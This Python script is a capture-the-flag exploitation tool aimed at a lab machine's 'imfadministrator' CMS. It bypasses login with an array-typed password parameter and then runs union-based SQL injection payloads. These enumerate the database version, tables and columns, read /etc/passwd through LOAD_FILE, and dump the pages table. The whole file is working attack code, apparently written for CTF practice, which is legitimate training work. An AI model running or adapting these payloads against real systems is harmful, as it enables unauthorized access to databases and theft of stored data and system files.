#!/usr/bin/env python3
"""IMF CTF - SQL injection exploitation script"""
import requests, re, sys

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

def sqli(payload):
    r = s.get(f'http://192.168.1.113/imfadministrator/cms.php?pagename={payload}')
    return r.text

print("=== ORDER BY test ===")
for i in range(1, 6):
    t = sqli(f"home' ORDER BY {i}-- -")
    print(f"ORDER BY {i}: Warning={'Warning' in t}")

print("\n=== UNION SELECT column count ===")
for cols in ['1', '1,2', '1,2,3', '1,2,3,4']:
    t = sqli(f"home' UNION SELECT {cols}-- -")
    has_warn = 'Warning' in t
    print(f"UNION {cols}: Warning={has_warn}")
    if not has_warn:
        m = re.search(r'<br /><br/>(.*?)</body>', t, re.DOTALL)
        if m: print(f"  Content: {m.group(1)[:300]}")

print("\n=== Database enumeration ===")
# version
t = sqli("home' UNION SELECT version()-- -")
m = re.search(r'<br /><br/>(.*?)</body>', t, re.DOTALL)
if m and 'Warning' not in m.group(1):
    print(f"  Version: {m.group(1)[:200]}")

# current database
t = sqli("home' UNION SELECT database()-- -")
m = re.search(r'<br /><br/>(.*?)</body>', t, re.DOTALL)
if m and 'Warning' not in m.group(1):
    print(f"  Database: {m.group(1)[:200]}")

# tables
t = sqli("home' UNION SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()-- -")
m = re.search(r'<br /><br/>(.*?)</body>', t, re.DOTALL)
if m and 'Warning' not in m.group(1):
    print(f"  Tables: {m.group(1)[:300]}")

# Try reading columns from pages table (likely)
t = sqli("home' UNION SELECT group_concat(column_name) FROM information_schema.columns WHERE table_schema=database()-- -")
m = re.search(r'<br /><br/>(.*?)</body>', t, re.DOTALL)
if m and 'Warning' not in m.group(1):
    print(f"  All columns: {m.group(1)[:500]}")

# Try extracting data from all tables
t = sqli("home' UNION SELECT group_concat(table_name,0x3a,column_name) FROM information_schema.columns WHERE table_schema=database()-- -")
m = re.search(r'<br /><br/>(.*?)</body>', t, re.DOTALL)
if m and 'Warning' not in m.group(1):
    print(f"  Table:Column mapping: {m.group(1)[:500]}")

# Try to read /etc/passwd via LOAD_FILE
t = sqli("home' UNION SELECT LOAD_FILE('/etc/passwd')-- -")
m = re.search(r'<br /><br/>(.*?)</body>', t, re.DOTALL)
if m and 'Warning' not in m.group(1) and 'root' in m.group(1):
    print(f"  LOAD_FILE works! First 300 chars: {m.group(1)[:300]}")
else:
    print("  LOAD_FILE: no access or not working")

# flag search
t = sqli("home' UNION SELECT group_concat(pagename,0x3a,pagedata SEPARATOR 0x0a) FROM pages-- -")  
m = re.search(r'<br /><br/>(.*?)</body>', t, re.DOTALL)
if m and 'Warning' not in m.group(1):
    print(f"\n=== Pages table dump ===\n{m.group(1)[:1000]}")
